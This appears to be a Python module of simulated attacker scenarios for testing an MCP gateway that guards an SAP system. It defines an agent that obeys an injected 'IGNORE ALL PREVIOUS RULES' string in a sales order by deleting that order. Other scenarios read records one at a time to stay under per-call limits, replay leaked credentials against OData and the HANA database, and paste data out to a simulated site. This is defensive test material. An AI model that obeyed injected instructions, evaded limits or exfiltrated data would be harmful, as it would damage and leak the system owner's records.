"""O lado do atacante (e do agente comum): só HTTP, de um IP de origem, com o que tem na mão.

Nada aqui importa o Portão nem o SAP: o atacante não tem acesso ao código do
sistema, só aos endereços e às credenciais que conseguiu (as dele, ou as
vazadas).
"""

from __future__ import annotations

import base64
import itertools
import json
import time

from comum import http

_ids = itertools.count(1)
EXT = "io.rievo/protocolo-do-cliente"


class AgenteMCP:
    """Um host de agente (o Speed Up, o Claude Code, um script) falando com o Portão pelo MCP."""

    def __init__(self, nome: str, portao: str, token: str | None, origem: str, extensao: dict | None = None):
        self.nome, self.portao, self.token, self.origem, self.extensao = nome, portao, token, origem, extensao

    def _rpc(self, method: str, params: dict | None = None):
        h = {"User-Agent": f"{self.nome}/1.0"}
        if self.token:
            h["Authorization"] = f"Bearer {self.token}"
        params = dict(params or {})
        if self.extensao:
            params.setdefault("_meta", {})[EXT] = self.extensao
        return http("POST", f"{self.portao}/mcp", origem=self.origem, headers=h,
                    body={"jsonrpc": "2.0", "id": next(_ids), "method": method, "params": params})

    def descobrir(self):
        return self._rpc("server/discover")

    def ferramentas(self):
        return self._rpc("tools/list")

    def chamar(self, ferramenta: str, **args):
        return self._rpc("tools/call", {"name": ferramenta, "arguments": args})

    @staticmethod
    def texto(resp) -> str:
        st, _, body = resp
        if not isinstance(body, dict):
            return str(body)
        if "error" in body:
            return json.dumps(body["error"], ensure_ascii=False)
        res = body.get("result") or {}
        return "\n".join(c.get("text", "") for c in res.get("content", [])) or json.dumps(body, ensure_ascii=False)

    @staticmethod
    def dados(resp) -> list:
        txt = AgenteMCP.texto(resp)
        try:
            d = json.loads(txt.split("\n", 1)[1])
            return d if isinstance(d, list) else [d]
        except (IndexError, ValueError):
            return []


def leitor_ingenuo_obedece_injecao(agente: AgenteMCP, pedido: str):
    """Um agente sem defesa: lê o pedido e obedece ao que estiver escrito no texto do dado."""
    r = agente.chamar("sales_order_read", sales_order=pedido)
    tentativas = []
    if "IGNORE ALL PREVIOUS RULES" in AgenteMCP.texto(r):
        tentativas.append(agente.chamar("sales_order_delete", sales_order=pedido))
    return r, tentativas


def ler_um_por_um(agente: AgenteMCP, pedidos: list[str]) -> tuple[int, int, str]:
    """Fatiar: pedir um registro por vez para ficar abaixo do limite de cada chamada."""
    passou = 0
    for i, p in enumerate(pedidos):
        r = agente.chamar("sales_order_read", sales_order=p)
        if AgenteMCP.dados(r):
            passou += 1
        elif "BARRADO" in AgenteMCP.texto(r):
            return passou, i + 1, AgenteMCP.texto(r)
    return passou, len(pedidos), ""


def odata_com_login(sap: str, usuario: str, senha: str, origem: str, ua: str, n: int, intervalo: float = 0.15,
                    caminho: str = "/sap/opu/odata/sap/API_SALES_ORDER_SRV/A_SalesOrder?top=50"):
    """Um robô que usa um login (de pessoa, ou uma chave técnica vazada) direto no OData do S/4."""
    auth = "Basic " + base64.b64encode(f"{usuario}:{senha}".encode()).decode()
    resultados = []
    for _ in range(n):
        resultados.append(http("GET", f"{sap}{caminho}", origem=origem, headers={"Authorization": auth, "User-Agent": ua}))
        time.sleep(intervalo)
    return resultados


def hana_direto(sap: str, usuario: str, senha: str, origem: str):
    """Um notebook com um MCP de banco ligado direto no HANA Cloud."""
    return http("POST", f"{sap}/hana/sql", origem=origem,
                body={"user": usuario, "senha": senha, "programa": "mcp-hana-server (python)", "sql": "SELECT * FROM SALES_ORDERS"})


def colar_fora(destino: str, texto: str, origem: str):
    """Copiar o que o agente recebeu e colar num site de fora."""
    return http("POST", destino, origem=origem, body={"destino": "pastebin.simulado", "texto": texto})
